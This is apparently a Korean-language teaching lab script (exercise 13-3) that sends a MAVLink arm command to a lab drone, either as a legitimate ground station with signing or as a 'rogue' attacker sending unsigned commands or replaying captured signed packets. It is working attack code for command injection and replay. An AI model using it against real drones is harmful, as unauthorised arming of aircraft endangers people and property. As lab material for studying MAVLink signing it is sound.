#!/usr/bin/env python3
"""실습 13-3: 드론에 시동(ARM) 명령을 보낸다.
  python3 send_arm.py --as gcs  --signed           # 정상 지상국: 서명해서 보냄, 보낸 바이트를 캡처
  python3 send_arm.py --as rogue                    # 공격자: 서명 없이 보냄
  python3 send_arm.py --as rogue --replay FILE      # 공격자: 캡처해 둔 정상 명령을 그대로 다시 보냄
"""
import argparse, socket, sys, time
sys.path.insert(0, "/lab/labs/ch13")
from mav_common import mavutil, enable_signing

DRONE = ("10.50.0.20", 14550)
p = argparse.ArgumentParser()
p.add_argument("--as", dest="who", choices=["gcs", "rogue"], required=True)
p.add_argument("--signed", action="store_true")
p.add_argument("--replay")
p.add_argument("--arm", type=int, default=1)
a = p.parse_args()

if a.replay:
    data = open(a.replay, "rb").read()
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM); s.sendto(data, DRONE)
    print(f"[rogue] 캡처한 {len(data)}바이트를 다시 보냄"); sys.exit(0)

sysid = 255 if a.who == "gcs" else 66
conn = mavutil.mavlink_connection(f"udpout:{DRONE[0]}:{DRONE[1]}", source_system=sysid, source_component=190)
if a.signed:
    enable_signing(conn, link_id=2, allow_unsigned=True)
msg = conn.mav.command_long_encode(1, 1, mavutil.mavlink.MAV_CMD_COMPONENT_ARM_DISARM, 0, a.arm, 0, 0, 0, 0, 0, 0)
raw = msg.pack(conn.mav)
conn.write(raw)
if a.who == "gcs":
    import os; os.makedirs("/captures/ch13", exist_ok=True)
    open("/captures/ch13/gcs-arm.bin", "wb").write(raw)
ack = conn.recv_match(type="COMMAND_ACK", blocking=True, timeout=3)
print(f"[{a.who}] 시동 명령 {'수락됨' if ack else '응답 없음(거부되었거나 버려짐)'} ({len(raw)}바이트, 서명 {'있음' if a.signed else '없음'})")
